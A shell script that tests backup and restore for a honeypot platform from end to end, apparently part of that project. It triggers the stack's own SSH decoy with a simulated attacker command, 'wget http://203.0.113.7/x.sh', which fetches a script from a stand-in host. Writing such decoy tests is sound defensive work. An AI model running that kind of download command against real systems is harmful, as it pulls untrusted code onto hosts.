#!/bin/sh
# Backup and restore on a new host, end to end, with the real installer (docs/backups.md, docs/verification.md).
#
#   sh scripts/verify-restore.sh CHECKOUT WORKDIR
#
# Installs a research stack in WORKDIR/first, attacks its SSH decoy, backs it up, destroys it with its volumes, installs
# a second stack in WORKDIR/second, restores the backup as docs/backups.md says, and checks the incident survived and
# the bundled sensor reports again. Needs Docker Compose, curl and sshpass, and ports 19720-19722 free; the image is
# DF_IMAGE:DF_VERSION (the published one by default). Takes about eight minutes, two of them the restore's wait.
# WORKDIR is deleted first: give it a folder of its own.
set -eu
SRC=$1; W=$2
case $W in /*) ;; *) W=$PWD/$W ;; esac
export DF_FETCH=0 DF_PROFILE=research
q() { docker compose exec -T postgres psql -U df -d deceptionfield -tAc "$1"; }
attack() {  # $1 password, $2 command
  sshpass -p "$1" ssh -p 19722 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -o PreferredAuthentications=password root@127.0.0.1 "$2" >/dev/null 2>&1 || true
}
stop_all() { docker compose stop manager worker sensor ingress enrich-worker fetch-worker intel-worker ai-worker cloud-worker caddy tunnel >/dev/null 2>&1; }
rm -rf "$W"; mkdir -p "$W"

echo "== 1. first host: install, attack, back up"
DF_HOME=$W/first sh "$SRC/install.sh" > "$W/install-first.log" 2>&1
cd "$W/first"
attack 'Winter2026!' 'uname -a; wget http://203.0.113.7/x.sh'
sleep 8
echo "sessions: $(q "select count(*) from deceptionfield_observation where detail->'session' is not null")"
docker compose run --rm -T backup now 2>/dev/null | grep backup:
for archive in backups/df-*.tar.gz; do :; done  # The glob sorts by name, so by time: the last is the newest.
cp "$archive" "$W/"; archive=$(basename "$archive")
echo "archive holds: $(tar -tzf "$W/$archive" | grep -v '/$' | tr '\n' ' ')"
docker compose down -v >/dev/null 2>&1; cd "$W"; rm -rf "$W/first"

echo "== 2. new host: install, restore"
DF_HOME=$W/second sh "$SRC/install.sh" > "$W/install-second.log" 2>&1
cd "$W/second"
cp "$W/$archive" backups/
stop_all
docker compose run --rm -T backup restore "$archive" 2>&1 | grep -q "the stack is running" && echo "restore refused while services ran: yes"
sleep 125
docker compose run --rm -T backup restore "$archive" 2>/dev/null | grep restore:
for out in backups/restore-*; do :; done

echo "== 3. manager/ only: the sensor's key is refused, and it says so"
cp -a "$out/manager/." manager/; chown -R 10001:10001 manager
docker compose up -d >/dev/null 2>&1; sleep 20
echo "login: $(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:19720/login/)"
echo "incidents: $(q 'select count(*) from deceptionfield_incident')"
docker compose logs sensor 2>&1 | grep -o "sensor: the manager refused this sensor's key[^;]*" | head -1

echo "== 4. sensor/ too: it reports again"
docker compose stop sensor >/dev/null 2>&1
cp -a "$out/sensor/." sensor/; chown -R 10001:10001 sensor
docker compose up -d sensor >/dev/null 2>&1; sleep 15
docker compose logs sensor 2>&1 | grep -o "sensor: the manager accepts this sensor's key again" | head -1
attack 'Summer2026!' 'cat /etc/hostname'
sleep 10
echo "sessions: $(q "select count(*) from deceptionfield_observation where detail->'session' is not null")"
echo "commands: $(q "select string_agg(detail->'session'->>'commands', ' | ' order by id) from deceptionfield_observation where detail->'session' is not null")"
